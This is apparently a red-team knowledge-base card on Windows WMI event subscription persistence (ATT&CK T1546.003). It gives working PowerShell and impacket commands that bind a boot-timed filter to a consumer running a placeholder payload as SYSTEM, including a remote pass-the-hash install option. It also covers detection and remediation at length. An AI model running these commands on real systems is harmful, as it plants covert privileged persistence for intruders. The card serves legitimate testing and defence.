---
id: PERS-WMI-EVENT-SUB
title: "WMI Event Subscription Persistence"
category: persistence
attack: ["T1546.003"]
platforms: ["windows"]
tags: ["wmi", "fileless", "event-subscription", "system", "stealth"]
tools: ["powershell", "wmic", "impacket", "mofcomp"]
risk: medium
---
# WMI Event Subscription Persistence

> **ATT&CK:** T1546.003 · **Category:** Persistence · **Platforms:** windows · **OPSEC risk:** medium

## Overview

A permanent WMI event subscription ties an __EventFilter (a WQL trigger such as system uptime, logon, or process start) to an event consumer (CommandLineEventConsumer or the fileless ActiveScriptEventConsumer) via a __FilterToConsumerBinding. Once bound, the WMI service executes the payload as SYSTEM whenever the trigger fires, with the subscription stored in the WMI repository so it survives reboots. It is a favored fileless, admin-level persistence technique because it leaves no autorun binary on disk and historically evaded many AV products.

## Commands

```bash
# Creates the filter; this WQL fires ~3-5 minutes after boot. Logon or Win32_Process creation triggers are common alternatives.
$F = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='<NAME>'; EventNamespace='root\cimv2'; QueryLanguage='WQL'; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 200 AND TargetInstance.SystemUpTime < 320"}
# CommandLineEventConsumer runs a command; swap for ActiveScriptEventConsumer to run inline VBScript/JScript fileless.
$C = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='<NAME>'; CommandLineTemplate='C:\Windows\System32\cmd.exe /c <PAYLOAD>'}
# Binds filter to consumer; the subscription persists in %SystemRoot%\System32\wbem\Repository\OBJECTS.DATA and runs as SYSTEM.
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$F; Consumer=$C}
# Installs an ActiveScriptEventConsumer remotely using an intrinsic timer event; add -hashes <HASH> for pass-the-hash.
impacket-wmipersist <DOMAIN>/<USER>:<PASS>@<TARGET> install -name <NAME> -vbs <SCRIPT>.vbs -timer 60000
# Enumerate/verify existing subscriptions — also the core defensive hunt query.
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding; Get-WmiObject -Namespace root\subscription -Class __EventFilter; Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer
# Cleanup; remove the matching consumer and FilterToConsumerBinding objects as well.
Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='<NAME>'" | Remove-WmiObject
```

## Detection & OPSEC

on modern Windows the Microsoft-Windows-WMI-Activity/Operational log records permanent subscription activity — EID 5861 (permanent consumer bound to a filter) is the key artifact, with 5859/5860 for event-consumer activation. Sysmon provides the canonical detection via EID 19 (WmiEventFilter), 20 (WmiEventConsumer) and 21 (FilterToConsumerBinding). Execution surfaces as WmiPrvSE.exe, or scrcons.exe for ActiveScriptEventConsumer, spawning cmd/powershell — anomalous parentage EDR flags. Permanent subscriptions are rare outside management agents (SCCM, monitoring), so any new CommandLineEventConsumer/ActiveScriptEventConsumer is high-signal. The technique is fileless and historically stealthy, but is now well-instrumented, so it is only quiet where WMI/Sysmon logging is absent.

## Remediation

Deploy Sysmon with WMI logging (EID 19/20/21) and enable the Microsoft-Windows-WMI-Activity/Operational channel; alert on permanent consumer creation and on WmiPrvSE.exe/scrcons.exe spawning interpreters. Baseline legitimate permanent subscriptions from management agents and alert on anything else; hunt periodically with Get-WmiObject over root\subscription and Autoruns (WMI tab). Restrict remote WMI/DCOM/WinRM and local admin, enforce least privilege, and centralize logs to a SIEM. Remediate by removing unauthorized __EventFilter, consumer and __FilterToConsumerBinding objects and deploy EDR with WMI-persistence coverage.

## References

- https://attack.mitre.org/techniques/T1546/003/
- https://github.com/fortra/impacket/blob/master/examples/wmipersist.py
- https://pentestlab.blog/2020/01/21/persistence-wmi-event-subscription/

